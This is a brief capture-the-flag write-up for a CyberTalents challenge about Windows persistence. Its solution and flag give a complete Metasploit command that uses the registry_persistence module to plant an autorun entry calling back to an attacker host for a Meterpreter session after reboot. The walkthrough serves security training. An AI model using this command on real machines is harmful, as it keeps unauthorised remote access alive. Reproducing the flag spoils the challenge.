# Persistence

| Field | Details |
| :--- | :--- |
| **Platform** | CyberTalents |
| **Category** |  |
| **Difficulty** | Easy |

---

## Challenge Description

> Challenge: Configure Meterpreter persistence through a Windows autorun registry entry so a session can be re-established after the system restarts.

---

## Solution

The prompt asks for a single Metasploit command to set up Windows registry autorun persistence with a `7`-minute post-reboot delay, local port `1337`, and local host IP `192.168.0.177`.

Using the `exploit/windows/local/registry_persistence` module, the `SLEEP_TIME` option takes seconds rather than minutes, so the 7-minute delay converts to `420` seconds (`7 * 60`). Passing `SLEEP_TIME`, `LPORT`, and `LHOST` directly to `run` alongside the module path forms the complete command required for submission.

---

## Flag

<details>
<summary>🚩 Reveal Flag</summary>

```text
run exploit/windows/local/registry_persistence SLEEP_TIME=420 LPORT=1337 LHOST=192.168.0.177
```

</details>
